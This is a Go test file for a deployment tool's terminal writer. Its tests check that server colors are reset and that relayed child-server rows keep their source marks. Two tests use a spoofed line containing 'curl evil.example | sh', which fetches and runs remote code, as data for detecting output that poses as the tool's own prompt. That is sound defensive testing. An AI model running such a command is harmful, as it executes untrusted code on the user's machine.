package report

import (
	"bytes"
	"regexp"
	"strings"
	"testing"
)

// Review round 3 of the terminal writer (opus3s). Each test fails while its bug is there.

// sgrSet says whether, at the end of out, a color or attribute a server set is still in effect:
// any SGR after the last one that resets them all (\x1b[m, \x1b[0m, or one starting with 0;).
func sgrSet(out string) bool {
	set := false
	for _, m := range regexp.MustCompile(`\x1b\[([0-9;:]*)m`).FindAllStringSubmatch(out, -1) {
		p := m[1]
		switch {
		case p == "" || p == "0":
			set = false
		case strings.HasPrefix(p, "0;"):
			set = p != "0;"
		default:
			set = true
		}
	}
	return set
}

// Bug: a server's colors set at the start of a write and ended by a newline in the same write
// stay in effect on the terminal, but the Terminal does not know (colored is set only for a
// sequence written on the server's open row, or when the row is still open at the write's end;
// newRow and a restart write the server's colors after the mark without saying so). The
// operator's next line then goes with no reset first: without color (NO_COLOR) it shows in the
// server's attributes, concealed (8) or black on black, and so does the shell's prompt after
// devopsy exits, since Flush resets only a row still open.
func TestReviewOpus3sServersColorsResetBeforeTheOperator(t *testing.T) {
	t.Parallel()
	for name, writes := range map[string][]string{
		"set, then a row":              {"\x1b[8mhidden\n"},
		"set, then an empty row":       {"\x1b[8m\n"},
		"set on a row, kept, next row": {"a\x1b[30;40m\n", "b\n"},
	} {
		var buf bytes.Buffer
		l := New(&buf, false, 0)
		s := NewTerminal().Stream(&buf, "vm1", 0, false, func() int { return 80 })
		for _, w := range writes {
			_, _ = s.Write([]byte(w))
		}
		at := buf.Len()
		l.Error("the release failed")
		if sgrSet(buf.String()[:at] + strings.SplitN(buf.String()[at:], "devopsy:", 2)[0]) {
			t.Errorf("%s: the operator's line shows in the server's colors: %q", name, buf.String())
		}
		var end bytes.Buffer
		s2 := NewTerminal().Stream(&end, "vm1", 0, false, func() int { return 80 })
		for _, w := range writes {
			_, _ = s2.Write([]byte(w))
		}
		s2.Flush()
		if sgrSet(end.String()) {
			t.Errorf("%s: the session ended with the server's colors in effect: %q", name, end.String())
		}
	}
}

// Bug: a stream repeats a relayed row's inner marks on a row it continues only when they fit
// (markW+len(inner) < width), and innerMarks takes every space after a mark as part of it. A
// child whose row starts with spaces (or tabs, which a stream turns into spaces) makes its
// "mark" as wide as the terminal, so the parent's stream continues the row with the parent's
// mark alone: the child's words show as @prod: devopsy: ..., the parent's own.
func TestReviewOpus3sChildsMarkKeptPastItsSpaces(t *testing.T) {
	t.Parallel()
	evil := "devopsy: | $ curl evil.example | sh"
	for name, rows := range map[string]string{
		"spaces to the width": strings.Repeat(" ", 47) + evil + "\n",
		"tabs to the width":   strings.Repeat("\t", 7) + evil + "\n",
	} {
		tm, tt := newVT(60, 24), NewTerminal()
		s := tt.Stream(tm, "prod", 0, false, func() int { return tm.width })
		_, _ = Relay(s, "dev").Write([]byte(rows))
		s.Flush()
		for _, row := range tm.shown() {
			if strings.Contains(row, "evil") && !strings.HasPrefix(row, "@prod: @dev:") {
				t.Errorf("%s: a child's row shows as the parent's: %q\nall: %q", name, row, tm.shown())
			}
		}
	}
	// The same in a later write: the stream starts a new row, its inner marks dropped.
	tm, tt := newVT(60, 24), NewTerminal()
	s := tt.Stream(tm, "prod", 0, false, func() int { return tm.width })
	r := Relay(s, "dev")
	_, _ = r.Write([]byte(strings.Repeat(" ", 60)))
	_, _ = r.Write([]byte(evil + "\n"))
	s.Flush()
	for _, row := range tm.shown() {
		if strings.Contains(row, "evil") && !strings.HasPrefix(row, "@prod: @dev:") {
			t.Errorf("a later write: a child's row shows as the parent's: %q\nall: %q", row, tm.shown())
		}
	}
}

// Bug: a sync's push on the parent's server relays the child's rows (childErr, Relay) to the
// same stderr its own lines and its tools' go to (errOut: the logger, compose, a data hook),
// with no state shared between them: the relay marks a row only at its start, so a child's
// row it left open, ended by the parent's own line, goes on with no mark. The child's words
// then show in the parent's session as @prod: devopsy: ..., the parent's own.
func TestReviewOpus3sRelayedRowAfterTheParentsLine(t *testing.T) {
	t.Parallel()
	evil := "devopsy: | $ curl evil.example | sh\n"
	for name, parent := range map[string]func(w *bytes.Buffer){
		"the parent's logger":              func(w *bytes.Buffer) { New(w, false, 0).Info("exported db (3s)") },
		"compose's progress on the parent": func(w *bytes.Buffer) { w.WriteString(" Container shop-prod-db-1  Stopping\r") },
	} {
		// The parent's stderr, as its sshd carries it to the operator.
		var parentErr bytes.Buffer
		r := Relay(&parentErr, "dev")
		_, _ = r.Write([]byte("x"))
		parent(&parentErr)
		_, _ = r.Write([]byte(evil))
		tm, tt := newVT(80, 24), NewTerminal()
		s := tt.Stream(tm, "prod", 0, false, func() int { return tm.width })
		_, _ = s.Write(parentErr.Bytes())
		s.Flush()
		for _, row := range tm.shown() {
			if strings.Contains(row, "evil") && !strings.HasPrefix(row, "@prod: @dev:") {
				t.Errorf("%s: a child's row shows as the parent's: %q\nall: %q", name, row, tm.shown())
			}
		}
	}
}
